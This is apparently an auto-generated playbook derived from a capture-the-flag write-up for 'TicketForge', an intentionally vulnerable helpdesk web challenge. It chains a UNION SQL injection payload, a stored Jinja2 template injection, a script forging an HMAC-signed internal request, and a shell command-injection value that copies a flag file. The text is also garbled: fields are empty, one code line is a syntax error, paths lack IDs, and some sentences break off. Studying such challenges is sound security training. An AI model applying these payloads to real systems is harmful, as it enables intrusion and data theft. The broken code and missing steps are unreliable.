# TicketForge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-215823697B986160`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/ticketforge/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/ticketforge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Another vulnerable Helpdesk, you should be able to get RCE... or not? :3 Files: src/

## Concept

Another vulnerable Helpdesk, you should be able to get RCE... or not? :3 Files: src/

## Objective

Reproduce the documented solution for TicketForge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bug 1 — SQL Injection in ticket search (`/search?q=`)
- Bug 1 — SQL Injection in ticket search (`/search?q=`) (command 2)
- Bug 2 — Stored SSTI in report template (`/report//template`)
- Bug 3 — Forged internal export request (`POST /internal/export`)

## Tools

python

## Phases

### exploitation: Bug 1 — SQL Injection in ticket search (`/search?q=`)

String interpolation with no parameterization. WAF strips % but not quotes or UNION syntax. Use UNION-based injection to extract: reports.report_api_key (needed for report access) export_profiles.id (needed for worker job)

```python
sql = f"SELECT id, title, snippet FROM tickets WHERE title LIKE '%{needle}%' ..."
```

### exploitation: Bug 1 — SQL Injection in ticket search (`/search?q=`) (command 2)

String interpolation with no parameterization. WAF strips % but not quotes or UNION syntax. Use UNION-based injection to extract: reports.report_api_key (needed for report access) export_profiles.id (needed for worker job)

```bash
/search?q=' UNION SELECT report_api_key,2,3 FROM reports--
```

### analysis: Bug 2 — Stored SSTI in report template (`/report//template`)

Update a report's body with a Jinja2 expression. The preview endpoint renders it with SandboxedEnvironment but the context contains secrets: Payload: store {{ integrations.exports.key }} as report body, then GET /report//preview → leaks JOB_HMAC_SECRET.

```python
context = {
    "integrations": {
        "exports": {"key": JOB_HMAC_SECRET}
    }
}
rendered = ssti_env.from_string(report["body"]).render(**context)
```

### analysis: Bug 3 — Forged internal export request (`POST /internal/export`)

The endpoint verifies HMAC-SHA256(secret, raw_body) via X-Signature header. We now have the secret from Step 2. This queues a worker job under the chosen export profile.

```python
import hmac, hashlib, json, requests

secret = b""
body = json.dumps({"profile_id": }).encode()
sig = hmac.new(secret, body, hashlib.sha256).hexdigest()

requests.post('/internal/export', data=body,
              headers={'X-Signature': sig, 'Content-Type': 'application/json'})
```

### exploitation: Bug 4 — 2nd-order command injection in worker (`archive_name` field)

The worker runs: archive_name is read from the database (set earlier via profile editor). Whitespace is normalized but shell metacharacters are not escaped. Set profile archive_name to: After the worker runs, retrieve /exports/flag.txt.

```python
cmd = f"tar -czf {EXPORTS_DIR}/{archive_name}.tgz -C {source_dir} ."
subprocess.run(cmd, shell=True, ...)
```

### exploitation: Bug 4 — 2nd-order command injection in worker (`archive_name` field) (command 2)

The worker runs: archive_name is read from the database (set earlier via profile editor). Whitespace is normalized but shell metacharacters are not escaped. Set profile archive_name to: After the worker runs, retrieve /exports/flag.txt.

Documented artifact:
daily; cat /flag > /app/public/exports/flag.txt #

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/ticketforge/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/ticketforge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
